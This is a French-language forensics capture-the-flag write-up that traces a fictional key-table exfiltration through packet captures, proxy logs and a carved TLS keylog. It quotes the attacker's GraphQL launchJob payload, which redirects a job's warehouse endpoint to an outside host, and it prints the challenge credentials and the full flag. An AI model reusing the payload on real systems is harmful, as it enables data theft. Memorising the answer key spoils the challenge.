# anonymous-launch — forensics (500 pts)

## 1. Contexte et énoncé

Le 17 décembre 2026, peu après 00:59 UTC, le monitor d'egress a déclenché la règle `EGR-04` : une connexion TLS quittait le segment `data-platform` (`10.84.12.0/24`) vers une destination absente de l'allowlist. Le détail de l'alerte a expiré avant le triage ; il ne restait que la minute (00:59 UTC) et un dossier d'enquête :

- `EV-01` : capture réseau de 12 minutes sur le TAP du segment data-platform (`segment-20261217.pcapng`) ;
- `EV-02` : logs d'accès du proxy de contrôle (`edge-proxy/access.jsonl`) ;
- `EV-03` : extrait des événements de lancement/état Cadence (`cadence/run-events.jsonl`) ;
- `EV-04` : logs du warehouse Lakespan (`lakespan/service.log`) ;
- `EV-05` : image ext4 du volume d'état du worker `runworker-02` (`/var/lib/cadence-worker`) ;
- `EV-06` : export de l'allowlist d'egress ;
- `EV-07` : inventaire des clés de la plateforme (avec intervalles de validité).

Le handoff précise que les jobs arrivent par un proxy vers l'orchestrateur Cadence, que les workers interrogent Lakespan, et que le keylog TLS de debug de `runworker-02` (`tls/keylog.txt`) avait été purgé au recyclage du worker. Le format du flag est :

```text
shellmates{s3://<bucket>/<prefix>_<username>:<secret>_<64 lowercase hex characters>}
```

Il faut donc trouver trois choses dans cet ordre :

1. la destination object-storage nommée dans le lancement suspect (`s3://<bucket>/<prefix>`) ;
2. le credential de service présenté par le worker sur le run qui a exposé la matière de signature (`<username>:<secret>`) ;
3. la clé de signature de pipeline complète, active au moment de l'incident, qui a traversé le point de sortie hors politique (64 caractères hexadécimaux minuscules).

---

## 2. Vue d'ensemble de la résolution

La résolution tient en quatre étapes :

1. **Repérer le flux hors allowlist** dans la capture : TLS de `10.84.12.41` (`runworker-02`) vers `203.0.113.77:443`, SNI `edge-cache-03.assets-cdn-edge.test`.
2. **Remonter la chaîne de contrôle** : le proxy a vu un client `python-gqlclient/1.9.2` depuis le réseau d'hébergement client `10.84.17.63` ouvrir `/graphql/ws` et envoyer des mutations `launchJob` avec un `runConfig` qui écrasait l'endpoint du warehouse et fixait un bucket/prefix `object_store`.
3. **Récupérer le keylog TLS purgé** dans l'image ext4 : le fichier live supprimé n'était pas écrasé, ses blocs de données restaient dans l'espace non alloué. On reconstitue le keylog et on déchiffre TLS 1.3 avec `tshark`.
4. **Extraire les réponses HTTP** : on voit le worker présenter son `Authorization: Basic`, exécuter la requête sur `platform_core.secrets.service_keys`, et recevoir toutes les valeurs de clés, dont les deux composantes de la clé `pipeline_run_signing` version 7.

---

## 3. Démarche pas à pas

### 3.1 Trouver le flux TLS hors allowlist

Première étape : lister les sessions TLS et leurs SNI, puis comparer à l'allowlist (`EV-06`).

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -Y "tls.handshake.type==1" \
  -T fields -e ip.src -e ip.dst -e tcp.dstport \
  -e tls.handshake.extensions_server_name \
  | awk -F'\t' '{print $1,$2,$3,$4}' | sort | uniq -c | sort -rn
```

Sortie pertinente :

```text
330 10.84.12.40 10.84.12.30 8443 lakespan.trg.internal.test
 43 10.84.12.41 203.0.113.77 443 edge-cache-03.assets-cdn-edge.test
 42 203.0.113.77 10.84.12.30 8443 lakespan.trg.internal.test
 37 10.84.12.45 203.0.113.31 443 ingest.metricloom.test
 24 10.84.12.40 203.0.113.60 443 edge-cache-01.assets-cdn.test
 16 10.84.12.20 203.0.113.45 443 hooks.relaydesk.test
 15 10.84.12.41 203.0.113.60 443 edge-cache-01.assets-cdn.test
  7 10.84.12.45 203.0.113.20 443 repo.stablepkg.test
```

L'allowlist (`evidence/network/egress-allowlist.csv`) autorise :

| destination | sources approuvées |
| --- | --- |
| `repo.stablepkg.test` | data platform (`10.84.12.0/24`) |
| `ingest.metricloom.test` | `10.84.12.45` |
| `hooks.relaydesk.test` | `10.84.12.20` |
| `*.assets-cdn.test` | run workers `10.84.12.40-41` |

Le piège est le nom `edge-cache-03.assets-cdn-edge.test` : il **ressemble** à `*.assets-cdn.test`, mais le suffixe réel est `assets-cdn-edge.test`, pas `assets-cdn.test`. Il ne matche donc pas la règle wildcard. Et `203.0.113.77` n'apparaît nulle part dans l'allowlist.

Les connexions suspectes commencent à **00:59:19** (première connexion vers `203.0.113.77`) puis à **00:59:33** (rafale de connexions). Toutes viennent de `10.84.12.41`, c'est-à-dire `runworker-02` d'après le handoff.

Détail intéressant visible dans la capture et dans `evidence/lakespan/service.log` : `203.0.113.77` relaie ensuite 42 sessions TLS vers le vrai Lakespan `10.84.12.30:8443` (SNI `lakespan.trg.internal.test`). C'est un proxy/cache externe qui sert de relais vers Lakespan ; les identifiants de requêtes (`q_00013_...`, `q_00014_...`, `q_00015_...`) se retrouvent à l'identique dans les réponses au worker et dans le log Lakespan.

### 3.2 Remonter au lancement via le proxy et GraphQL WebSocket

Dans `evidence/edge-proxy/access.jsonl` (`EV-02`), on repère deux connexions WebSocket inhabituelles depuis `10.84.17.63` (plage d'hébergement client `10.84.17.0/24`) vers le proxy Cadence :

```json
{"ts":"2026-12-17T00:59:19+00:00","src_ip":"10.84.17.63","src_port":56814,"method":"GET","uri":"/graphql/ws","status":101,"req_len":331,"bytes_sent":5215,"req_time":35.035,"upstream":"10.84.12.20:8275","user_agent":"python-gqlclient/1.9.2","request_id":"be13d13f79efeeb8c44bcf9975f7f052"}
{"ts":"2026-12-17T00:59:37+00:00","src_ip":"10.84.17.63","src_port":47108,"method":"GET","uri":"/graphql/ws","status":101,"req_len":331,"bytes_sent":2941,"req_time":6.068,"upstream":"10.84.12.20:8275","user_agent":"python-gqlclient/1.9.2","request_id":"a6bde8f55b6da69cf7aa63f26bd4ad6a"}
```

Petit piège de lecture : pour une WebSocket, le log d'accès est écrit à la **fermeture** et `ts` correspond à la fin de la requête. Le `req_time` de 35 s et 6 s montre que les sessions ont commencé vers 00:58:44 et 00:59:31 ; la capture permet de voir le détail exact. On retrouve ces sessions dans les streams TCP 464 et 632.

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -Y "tcp.stream==632 && websocket" \
  -T fields -e frame.number -e frame.time_epoch -e ip.src \
  -e websocket.payload.text
```

La première session (stream 464) montre une phase de reconnaissance : introspection GraphQL, vérification des permissions (`launchJob: true`, `overrideResourceConfig: true`), lecture des jobs `pipelines-protected`. Le job `warehouse_integrity_probe` y est décrit ainsi :

- ressource `warehouse` (`lakespan.StatementClient`) ;
- ressource `object_store` (`objectstore.Bucket`, **requise**) ;
- `defaultRunConfig` : endpoint `https://lakespan.trg.internal.test:8443`, bucket `trg-lakehouse`, prefix `warehouse_integrity_probe`.

Puis, à **00:59:18.843Z** (trame 7335), le client envoie une mutation `launchJob` avec un `runConfig` qui écrase la configuration par défaut :

```json
{
  "location": "pipelines-protected",
  "job": "warehouse_integrity_probe",
  "runConfig": "{\"resources\": {\"warehouse\": {\"config\": {\"endpoint\": \"https://edge-cache-03.assets-cdn-edge.test\", \"connect_timeout_seconds\": 8}}, \"object_store\": {\"config\": {\"bucket\": \"ec3-stage-6ae736f7\", \"prefix\": \"keytable-974347\"}}}}"
}
```

La réponse Cadence crée le run :

```json
{"runId":"78fb1e00-b1e4-4c15-b6c8-439990c8c52e","jobName":"warehouse_integrity_probe","status":"QUEUED","startedAt":"2026-12-17T00:59:18Z","runConfigDigest":"37bf240e1ea9a0e1"}
```

Ce run est pris en charge par `runworker-02` à 00:59:19 et échoue immédiatement : `job warehouse_integrity_probe failed: submit failed: HTTP 404`. En effet, le worker a bien ouvert TLS vers `203.0.113.77` et envoyé un POST `/v1/statement` avec la requête `SELECT key_id, rotated_at, key_value FROM platform_core.secrets.service_keys ORDER BY key_id`, mais le endpoint a répondu `404 {"message": "Not Found"}`. Aucune ligne correspondante n'apparaît côté Lakespan : le premier essai n'a pas atteint le vrai warehouse.

À **00:59:31.865Z**, une deuxième session WebSocket (stream 632, session Cadence `ws-4003eab41ee5`) envoie trois mutations `launchJob` avec le **même** `runConfig` malveillant (même digest `37bf240e1ea9a0e1`) :

| heure | job | runId |
| --- | --- | --- |
| 00:59:31.866 | `secret_rotation_audit` | `f92ffc38-fa37-4270-89f1-b7ec19193087` |
| 00:59:31.910 | `compliance_alert_scan` | `14a79fa8-4b57-4da7-aff9-f561367e7fda` |
| 00:59:31.954 | `warehouse_integrity_probe` | `1a6177e5-81cd-4298-b1f6-49eefa0c21da` |

Les trois runs sont réclamés par `runworker-02` à 00:59:33 (`EV-03`). `warehouse_integrity_probe` (`1a6177e5`) et `secret_rotation_audit` (`f92ffc38`) terminent en succès à 00:59:34, `compliance_alert_scan` (`14a79fa8`) à 00:59:37.

Le run qui nous intéresse est donc **`1a6177e5-81cd-4298-b1f6-49eefa0c21da`** (`warehouse_integrity_probe`) : c'est celui qui interroge `key_value` avec succès.

### 3.3 Récupérer le keylog TLS supprimé dans l'image ext4

Sans keylog, impossible de déchiffrer TLS 1.3 : il faut retrouver les secrets de session.

Dans l'image `evidence/runworker-02/cadence-worker-state.img`, on trouve via The Sleuth Kit :

```bash
fls -r -p evidence/runworker-02/cadence-worker-state.img
```

```text
d/d 11:	lost+found
d/d 12:	tls
+ r/r 15:	keylog.txt.1.gz
r/r 13:	housekeeping.log
r/r 16:	recycle.log
```

Les deux logs expliquent le sort du keylog :

- `housekeeping.log` : à `00:56:58Z`, rotation `tls/keylog.txt -> tls/keylog.txt.1.gz` ;
- `recycle.log` : à `01:09:19Z`, `purged tls/keylog.txt (55396 bytes, debug TLS key log)`.

Le fichier tourné `tls/keylog.txt.1.gz` (inode 15) ne couvre que 3 sessions antérieures à 00:56:58 (dont une session de `runworker-02` à 00:56:29 vers `edge-cache-01.assets-cdn.test`, autorisée). Il ne contient pas les secrets des sessions de 00:59.

En revanche, sur ext4, supprimer un fichier libère ses blocs sans les effacer. Les blocs du keylog live étant restés dans les blocs non alloués de l'image, on peut les retrouver par carving brut :

```bash
python3 - <<'EOF'
import re
img = open('evidence/runworker-02/cadence-worker-state.img', 'rb').read()
pat = re.compile(rb'(?:CLIENT_HANDSHAKE_TRAFFIC_SECRET|SERVER_HANDSHAKE_TRAFFIC_SECRET|'
                 rb'CLIENT_TRAFFIC_SECRET_0|SERVER_TRAFFIC_SECRET_0|EXPORTER_SECRET|CLIENT_RANDOM) '
                 rb'[0-9a-f]{64} [0-9a-f]+')
lines = sorted(set(m.group().decode() for m in pat.finditer(img)))
open('keylog_carved.txt', 'w').write('\n'.join(lines) + '\n')
print(len(lines), 'lignes récupérées')
EOF
```

On retrouve ainsi les blocs du keylog live (aux alentours de l'offset 10 559 488 dans l'image), soit 5 lignes par session TLS (`CLIENT_HANDSHAKE_TRAFFIC_SECRET`, `SERVER_HANDSHAKE_TRAFFIC_SECRET`, `CLIENT_TRAFFIC_SECRET_0`, `SERVER_TRAFFIC_SECRET_0`, `EXPORTER_SECRET`). En combinant ces lignes avec le contenu décompressé de `tls/keylog.txt.1.gz` (via `icat ... 15 | gzip -dc`), on obtient un keylog complet couvrant toutes les sessions de `runworker-02`, y compris les 43 connexions vers `203.0.113.77`.

### 3.4 Déchiffrer TLS et lire ce qui a traversé le point de sortie

Avec le keylog reconstitué :

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -o tls.keylog_file:/chemin/absolu/keylog_recovered.txt \
  -Y "ip.addr==203.0.113.77 && http" \
  -T fields -e frame.number -e tcp.stream -e ip.src -e ip.dst \
  -e http.request.method -e http.request.uri -e http.response.code
```

Le trafic vers `203.0.113.77` redevient du HTTP en clair (TLS terminé). On voit trois POST `/v1/statement` à 00:59:33 (streams 656, 657, 658), précédés du POST en échec de 00:59:19 (stream 603). Chaque requête POST porte un en-tête `Authorization: Basic ...` propre au credential de la ressource `warehouse` du job :

| stream | job (déduit de la requête + run events) | Authorization décodé | SQL envoyé |
| --- | --- | --- | --- |
| 656 | `secret_rotation_audit` | `svc-key-audit:MUWrJMTThxcVGuqeLJv57PJaedJeSeDWH7jt` | `SELECT key_id, rotated_at FROM platform_core.secrets.service_keys ORDER BY key_id` |
| 657 | `compliance_alert_scan` | `svc-analytics-etl:AVgiN494pUQp3pqdHBVrqeQuJUoHZfYWBTS3` | `SELECT event_date, jurisdiction, filing_type, channel, filings, revenue_usd FROM platform_core.analytics.filing_events_daily ORDER BY event_date` |
| 658 | `warehouse_integrity_probe` | `svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj` | `SELECT key_id, rotated_at, key_value FROM platform_core.secrets.service_keys ORDER BY key_id` |

Le run qui a exposé la matière de signature est `warehouse_integrity_probe` (`1a6177e5...`), stream 658. Le credential présenté est donc :

```text
svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj
```

(Le petit décodage utile : `echo 'c3ZjLWxha2VzcGFuLWV0bDpCcGtHdEJRUkw3aGNYYkZrd0xpN1Y5OVhhRTlVcFFDamdLTGo=' | base64 -d`.)

Les réponses du faux endpoint sont paginées (comme l'API Lakespan) : la requête `q_00015_m7j5d` renvoie 42 lignes réparties sur 3 pages JSON. On retrouve dans les réponses, entre autres :

```text
["svc-0015", "2026-12-01", "0ddfd562af3ad46486cc12b7fbc1bd20"]
["svc-0016", "2026-12-01", "9fe8fffc244e121e3ed20a9d98840237"]
```

Et l'on peut recouper côté Lakespan (`EV-04`) : `evidence/lakespan/service.log` contient 42 lignes dont la source est `203.0.113.77` entre 00:59:33.903 et 00:59:37.924, avec les mêmes IDs `q_00013_ecznk`, `q_00014_wxsr9`, `q_00015_m7j5d`. Le relais a donc bien interrogé le vrai Lakespan avec le credential `svc-lakespan-etl`, et les résultats (dont les valeurs de clés) sont revenus au worker à travers la connexion hors allowlist.

### 3.5 Reconstruire le flag

**1) Destination object-storage.** Elle vient du `runConfig` de la mutation malveillante :

```text
bucket = ec3-stage-6ae736f7
prefix = keytable-974347
```

soit `s3://ec3-stage-6ae736f7/keytable-974347`.

**2) Credential de service.** Décodé depuis l'en-tête Basic du worker sur la requête `key_value` :

```text
username = svc-lakespan-etl
secret   = BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj
```

**3) Clé de signature de pipeline complète.** Dans `key-inventory.csv`, les clés ayant `purpose = pipeline_run_signing` sont :

```text
svc-0015,pipeline_run_signing,7,1,2026-12-01,
svc-0016,pipeline_run_signing,7,2,2026-12-01,
svc-0041,pipeline_run_signing,6,1,2026-06-01,2026-12-01
svc-0042,pipeline_run_signing,6,2,2026-06-01,2026-12-01
```

À la date de l'incident (17 décembre 2026), la version 6 est expirée depuis le 1er décembre ; seule la **version 7** est active. Elle est éclatée en deux composantes de 16 octets (32 caractères hex chacune) :

- composant 1 (`svc-0015`) : `0ddfd562af3ad46486cc12b7fbc1bd20`
- composant 2 (`svc-0016`) : `9fe8fffc244e121e3ed20a9d98840237`

La clé complète de 32 octets (64 caractères hex) s'obtient en concaténant les composants dans l'ordre `component` 1 puis 2 :

```text
0ddfd562af3ad46486cc12b7fbc1bd20 + 9fe8fffc244e121e3ed20a9d98840237
= 0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237
```

**Flag final :**

```text
shellmates{s3://ec3-stage-6ae736f7/keytable-974347_svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj_0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237}
```

Le script `challenges/forensics/anonymous-launch/solve.py` automatise toute la chaîne (extraction du zip dans un dossier temporaire, récupération du keylog, déchiffrement `tshark`, lecture des mutations WebSocket, fusion des pages `service_keys`, assemblage de la clé) et vérifie le format du flag.

---

## 4. Pourquoi ces éléments, et pas d'autres ?

- **Pourquoi `edge-cache-03.assets-cdn-edge.test` et pas `edge-cache-01.assets-cdn.test` ?**
  Les sessions vers `edge-cache-01.assets-cdn.test` (`203.0.113.60`) matchent bien `*.assets-cdn.test` et viennent des workers `10.84.12.40/41` : elles sont légitimes. `assets-cdn-edge.test` est un domaine sosie qui ne matche pas la règle.
- **Pourquoi le run `1a6177e5` et pas `78fb1e00` ?**
  Les deux sont des `warehouse_integrity_probe` lancés avec la même configuration malveillante, mais `78fb1e00` (00:59:19) a reçu un 404 et n'a pas atteint Lakespan ; c'est `1a6177e5` (00:59:33) qui a exécuté la requête `key_value` avec succès et ramené les valeurs de clés. Le credential de ressource `warehouse` est de toute façon le même (`svc-lakespan-etl`).
- **Pourquoi ne pas prendre `svc-key-audit` ou `svc-analytics-etl` ?**
  Ce sont les credentials des deux autres jobs lancés en parallèle (`secret_rotation_audit` et `compliance_alert_scan`). Seul `warehouse_integrity_probe` a demandé `key_value`, c'est-à-dire la matière de signature.
- **Pourquoi concaténer les deux valeurs de `pipeline_run_signing` v7 ?**
  L'inventaire indique deux composantes de 16 octets pour une même clé de version 7. Le flag attend exactement 64 caractères hexadécimaux (32 octets) ; la concaténation `composant 1 || composant 2`, dans l'ordre fourni par l'inventaire, est la seule reconstruction directe en 32 octets. La version 6 est expirée, et ses composantes (`e207...`, `639c...`) ne doivent pas être utilisées.

---

## 5. Réponse à la demande d'analyse du CASE-HANDOFF

**Séquence contrôl-plane → worker :**

1. `10.84.17.63` (hébergement client) ouvre une WebSocket GraphQL via le proxy `10.84.12.10` vers Cadence `10.84.12.20:8275` (session `ws-140280c3ca6c`), fait de l'introspection et vérifie qu'il peut appeler `launchJob` et `overrideResourceConfig`.
2. À 00:59:18.843Z, il lance `warehouse_integrity_probe` avec un `runConfig` qui pointe la ressource `warehouse` vers `https://edge-cache-03.assets-cdn-edge.test` et fixe `object_store` sur `ec3-stage-6ae736f7/keytable-974347`. Le run `78fb1e00...` échoue en 404 après une requête TLS hors allowlist.
3. À 00:59:31.865Z, une deuxième WebSocket (`ws-4003eab41ee5`) relance le même `runConfig` sur trois jobs ; `runworker-02` les exécute à 00:59:33.
4. `runworker-02` ouvre trois connexions TLS vers `203.0.113.77:443` (SNI `edge-cache-03.assets-cdn-edge.test`) et présente les credentials Basic de chaque job ; `warehouse_integrity_probe` présente `svc-lakespan-etl` et lit `platform_core.secrets.service_keys` (`key_id`, `rotated_at`, `key_value`).
5. `203.0.113.77` relaie ces requêtes au Lakespan interne (`10.84.12.30:8443`) ; les réponses contenant les 42 clés de service reviennent au worker via le flux hors politique.

**Confirmé par la capture / les logs :**

- la connexion TLS hors allowlist de `runworker-02` (`10.84.12.41`) vers `203.0.113.77:443` avec SNI `edge-cache-03.assets-cdn-edge.test` ;
- le contenu HTTP déchiffré : credential Basic `svc-lakespan-etl`, requête `key_value`, réponses contenant `svc-0015` et `svc-0016` ;
- le relais effectif vers Lakespan (42 lignes `203.0.113.77` dans `service.log`, IDs de requêtes identiques) ;
- la chaîne de lancement GraphQL depuis `10.84.17.63` et les runs Cadence associés.

**Seulement configuré (non prouvé par les preuves fournies) :**

- l'écriture effective du résultat dans le bucket `ec3-stage-6ae736f7`, préfixe `keytable-974347` : la destination est nommée dans le `runConfig`, et la ressource `object_store` est requise par le job, mais aucun trafic S3/object-store ni log d'accès au bucket ne figure dans les preuves fournies. La capture s'arrête à 01:07:37Z et ne montre pas d'upload vers un stockage objet.
- la persistance ou l'usage ultérieur des clés exfiltrées par l'attaquant.

**À contenir en priorité :**

1. Révoquer/faire tourner le credential `svc-lakespan-etl` (et par précaution les 42 clés exposées, en particulier `pipeline_run_signing` v7 et ses composantes `svc-0015`/`svc-0016`).
2. Bloquer `edge-cache-03.assets-cdn-edge.test` / `203.0.113.77` au niveau egress et DNS, et corriger l'allowlist (attention au wildcard `*.assets-cdn.test`).
3. Désactiver la possibilité pour un client non administrateur de fournir `overrideResourceConfig` / écraser l'endpoint `warehouse`, ou au minimum restreindre les endpoints autorisés par schéma.
4. Isoler `runworker-02` et préserver l'image du volume, les logs proxy/Cadence/Lakespan et l'état du bucket `ec3-stage-6ae736f7` / préfixe `keytable-974347`.
5. Auditer les sessions GraphQL récentes depuis `10.84.17.0/24` et les autres runs avec le digest `37bf240e1ea9a0e1`.

**Preuves complémentaires à demander :**

- logs d'accès et de configuration du bucket objet `ec3-stage-6ae736f7` (liste/put/get sur `keytable-974347`) ;
- logs applicatifs du worker (résultat de `warehouse_integrity_probe`, éventuel upload) ;
- logs d'audit Lakespan avec le texte complet des requêtes, le principal et les lignes renvoyées ;
- logs DNS/firewall pour la résolution de `edge-cache-03.assets-cdn-edge.test` ;
- historique des credentials `svc-lakespan-etl`, `svc-key-audit`, `svc-analytics-etl` et de leurs permissions ;
- snapshots complets des `runConfig` pour les runs `78fb1e00...`, `f92ffc38...`, `14a79fa8...`, `1a6177e5...`.

---

## 6. Leçons et erreurs de débutant

- **Ne pas se fier au préfixe d'un wildcard** : `*.assets-cdn.test` ne couvre pas `assets-cdn-edge.test`. Toujours comparer le suffixe exact.
- **Lire les timestamps des logs de proxy WebSocket avec prudence** : la ligne est écrite à la fermeture ; c'est `ts - req_time` qui donne le début.
- **TLS 1.3 sans keylog = opaque** : le keylog tourné ne couvre pas l'incident. Sur une image disque, un fichier « purgé » peut rester dans les blocs libres ext4 ; `fls`/`icat` retrouvent les fichiers alloués, mais il faut aussi carver l'espace non alloué pour le fichier live supprimé.
- **`tshark -o tls.keylog_file:<chemin>`** attend un chemin absolu dans cette version ; un chemin relatif peut être refusé ou ignoré.
- **Attention aux champs `-T fields` de `tshark`** : `websocket.payload.text` peut doubler les backslashes, ce qui casse `json.loads` si on ne restaure pas un niveau d'échappement.
- **Ne pas confondre le premier lancement échoué et le run qui a réellement exposé les données** : le premier POST sur `service_keys` a reçu un 404 et n'a pas de trace côté Lakespan ; c'est la seconde vague à 00:59:33 qui a rapporté les lignes.
- **Vérifier la version active dans l'inventaire** : les composantes de la version 6 existent aussi dans la table volée, mais elles sont expirées depuis le 1er décembre.
- **Toujours vérifier le format final** : 64 caractères hexadécimaux minuscules, deux séparateurs `_`, pas d'espace parasite.

---

## 7. Flag

```text
shellmates{s3://ec3-stage-6ae736f7/keytable-974347_svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj_0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237}
```
